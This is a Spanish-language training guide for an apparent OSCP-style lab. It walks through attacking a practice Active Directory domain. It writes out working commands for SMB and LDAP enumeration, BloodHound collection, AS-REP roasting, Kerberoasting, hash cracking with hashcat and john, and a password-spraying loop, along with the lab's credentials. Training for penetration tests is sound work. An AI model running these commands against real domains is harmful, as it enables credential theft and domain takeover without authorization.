# Guía 05 · Active Directory

Ya pivotaste a la red corporativa `172.16.50.0/24`. Ahí vive el dominio **CORP.LOCAL** con el DC `dc01` (172.16.50.10) y el file server `files01` (172.16.50.20). Este es el bloque que más puntúa en la OSCP.

> A partir de aquí, antepón `proxychains4` a los comandos contra `172.16.50.x` (o usa la ruta de **ligolo** y omítelo). En los ejemplos lo omito por legibilidad.

Tu credencial de partida (loot de web01 `domain.env`): **`svc_web : Webpass123!`**.

---

## 1. Enumeración del dominio

### SMB
```bash
nxc smb 172.16.50.10                                  # OS, dominio, signing
nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!'      # validar credencial
nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!' --users    # usuarios del dominio
nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!' --groups
nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!' --shares
```
Usuarios que descubres: `Administrator`, `svc_web`, `jgarcia`, `mrossi`, `svc_sql`.

### Shares
```bash
smbclient -L //172.16.50.10/ -U 'corp.local\svc_web%Webpass123!'
# share [corp] -> léelo:
smbclient //172.16.50.10/corp -U 'corp.local\svc_web%Webpass123!' -c 'get welcome.txt'
cat welcome.txt          # 🏁 FLAG-DC01-USER + pista sobre svc_sql
```

### LDAP
```bash
nxc ldap 172.16.50.10 -u svc_web -p 'Webpass123!' --users
ldapsearch -x -H ldap://172.16.50.10 -D 'svc_web@corp.local' -w 'Webpass123!' \
  -b 'DC=corp,DC=local' '(objectClass=user)' sAMAccountName userAccountControl servicePrincipalName
```
En la salida LDAP verás dos **misconfiguraciones** clave:
- **`jgarcia`** tiene el bit `DONT_REQ_PREAUTH` en `userAccountControl` → candidato a **AS-REP roasting**.
- **`svc_sql`** tiene un `servicePrincipalName` (MSSQLSvc/…) → candidato a **Kerberoasting**.

### BloodHound (mapa del dominio)
```bash
/opt/install-extras.sh          # instala bloodhound.py (una vez)
bloodhound-python -u svc_web -p 'Webpass123!' -d corp.local -ns 172.16.50.10 -c All
# carga los .json en la GUI de BloodHound e importa. Buscarás:
#   - "Shortest paths to Domain Admins"
#   - marca svc_web como owned
```
BloodHound revela que **`svc_sql` es miembro de `Domain Admins`** (una cuenta de servicio sobre-privilegiada: el camino directo a DA).

---

## 2. AS-REP Roasting

Cuentas con "no requiere pre-autenticación Kerberos" permiten pedir un **AS-REP** cuya parte cifrada es **crackeable offline** sin conocer la contraseña.

```bash
# con lista de usuarios (sin credenciales):
impacket-GetNPUsers corp.local/ -dc-ip 172.16.50.10 -no-pass \
  -usersfile usuarios.txt -format hashcat -outputfile asrep.hash

# o autenticado (busca solos los vulnerables por LDAP):
impacket-GetNPUsers corp.local/svc_web:'Webpass123!' -dc-ip 172.16.50.10 -request -format hashcat
```
Crackear:
```bash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
john --wordlist=/usr/share/wordlists/rockyou.txt asrep.hash
```

## 3. Kerberoasting

Cuentas con **SPN** permiten pedir un **TGS** cuya parte cifrada va con el hash de la contraseña del **service account** → crackeable offline.

```bash
impacket-GetUserSPNs corp.local/svc_web:'Webpass123!' -dc-ip 172.16.50.10 -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```

> ⚠️ **Nota sobre ESTE laboratorio (importante).**
> El DC está montado con **Samba** (no Windows). Samba moderno **deshabilita RC4 en Kerberos** por seguridad, y tanto AS-REP roasting como Kerberoasting piden tickets RC4, por lo que **en este lab no obtendrás un hash crackeable** (verás errores tipo `KRB_AP_ERR_INAPP_CKSUM` o "no preauth"). **La metodología y los comandos de arriba son EXACTAMENTE los del examen real (Windows), y debes practicarlos hasta memorizarlos.** En este lab, la enumeración LDAP **sí** te muestra que `jgarcia` (no-preauth) y `svc_sql` (SPN) son las cuentas objetivo; para obtener sus credenciales aquí usarás **password spraying** (sección siguiente), que también es una técnica nuclear de la OSCP.

---

## 4. Password Spraying

Probar **una** contraseña común contra **muchos** usuarios (evita bloqueos). Las cuentas roasteables suelen tener contraseñas débiles: esa es la intuición.

```bash
# lista de usuarios (de la enumeración)
printf 'Administrator\njgarcia\nmrossi\nsvc_sql\nsvc_web\n' > users.txt

# spray de contraseñas típicas (una por una contra todos)
for p in sunshine letmein 'Autumn2023!' Password123 'Welcome1'; do
  nxc smb 172.16.50.10 -u users.txt -p "$p" --continue-on-success 2>/dev/null | grep '\[+\]'
done
```
Descubrirás:
```
[+] corp.local\jgarcia:sunshine
[+] corp.local\svc_sql:letmein        <- ¡y svc_sql es Domain Admin!
[+] corp.local\mrossi:Autumn2023!
```

> 💡 `nxc` con `--continue-on-success` no se detiene en el primer acierto. Para spraying real usa un usuario-lista y **una** password por pasada (no `--no-bruteforce`, que empareja 1:1).

### Validar y clasificar credenciales
```bash
nxc smb 172.16.50.10 -u svc_sql -p letmein        # ¿(Pwn3d!)? -> admin local en el DC
```
`svc_sql` es **Domain Admin** → tienes las llaves del reino.

---

## 5. Resumen de esta fase

Has conseguido, con la metodología del examen:
- Enumerar el dominio (SMB/LDAP/BloodHound).
- Identificar cuentas roasteables (AS-REP/Kerberoast) por su misconfig.
- Obtener credenciales por **spraying**: `jgarcia`, `mrossi` y sobre todo **`svc_sql` (Domain Admin)**.
- 🏁 Leído **FLAG-DC01-USER** del share `[corp]`.

➡️ Ahora el movimiento lateral y el dominio completo: [Guía 06 · Lateral Movement y Domain Admin](06-lateral-movement-da.md).
